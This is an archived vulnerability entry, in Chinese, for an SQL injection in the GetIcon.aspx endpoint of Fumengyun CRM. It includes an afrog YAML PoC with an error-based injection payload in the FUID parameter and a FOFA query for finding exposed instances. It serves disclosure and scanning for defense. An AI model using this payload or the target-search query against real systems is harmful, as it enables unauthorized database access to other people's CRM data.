---
title: 'fumengyun-crm-geticon-sqli: 孚盟云CRM GetIcon.aspx接口存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 孚盟云
product: 孚盟云CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/fumengyun-crm-geticon-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Oqg5HPx0EqK66TCnZWgkc9EChX6TAC79YYm8agsrnhzPULbMpBc3KA6zV7kzGKhUSo4kbCsmGFNQtyas4m9ZGoNpluhqwja_hDwycym02ReuWkR3QmK6DPWUMPbAbtHiWVVdbVqMyyKNMUY
references:
- https://mrxn.net/jswz/fumacrm-geticon-fuid-sqli.html
- https://cn-sec.com/archives/4391740.html
- https://www.ddpoc.com/DVB-2025-9616.html
---

# fumengyun-crm-geticon-sqli: 孚盟云CRM GetIcon.aspx接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Oqg5HPx0EqK66TCnZWgkc9EChX6TAC79YYm8agsrnhzPULbMpBc3KA6zV7kzGKhUSo4kbCsmGFNQtyas4m9ZGoNpluhqwja_hDwycym02ReuWkR3QmK6DPWUMPbAbtHiWVVdbVqMyyKNMUY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：孚盟云CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

孚盟云CRM GetIcon.aspx接口存在SQL注入漏洞fofa: app="孚盟软件-孚盟云"

## PoC

```yaml
id: fumengyun-crm-geticon-sqli

info:
  name: 孚盟云CRM GetIcon.aspx接口存在SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    孚盟云CRM GetIcon.aspx接口存在SQL注入漏洞
    fofa: app="孚盟软件-孚盟云"
  reference:
    - https://mp.weixin.qq.com/s/k4W5zrBJY3rMjgBWKhNoBw
  tags: fumengyun,crm,sqli
  created: 2025/08/21

rules:
  r0:
    request:
      method: GET
      path: /Common/GetIcon.aspx?FUID=-1'and+1=@@VERSION--
    expression: response.status == 500 && response.body.bcontains(b'Microsoft SQL Server')
expression: r0()
```

独立文件：[`pocs/2025/2025_fumengyun-crm-geticon-sqli-孚盟云crm-geticon-aspx接口存在sql注入漏洞.yaml`](../../pocs/2025/2025_fumengyun-crm-geticon-sqli-孚盟云crm-geticon-aspx接口存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/fumengyun-crm-geticon-sqli.yaml
- https://mrxn.net/jswz/fumacrm-geticon-fuid-sqli.html
- https://cn-sec.com/archives/4391740.html
- https://www.ddpoc.com/DVB-2025-9616.html
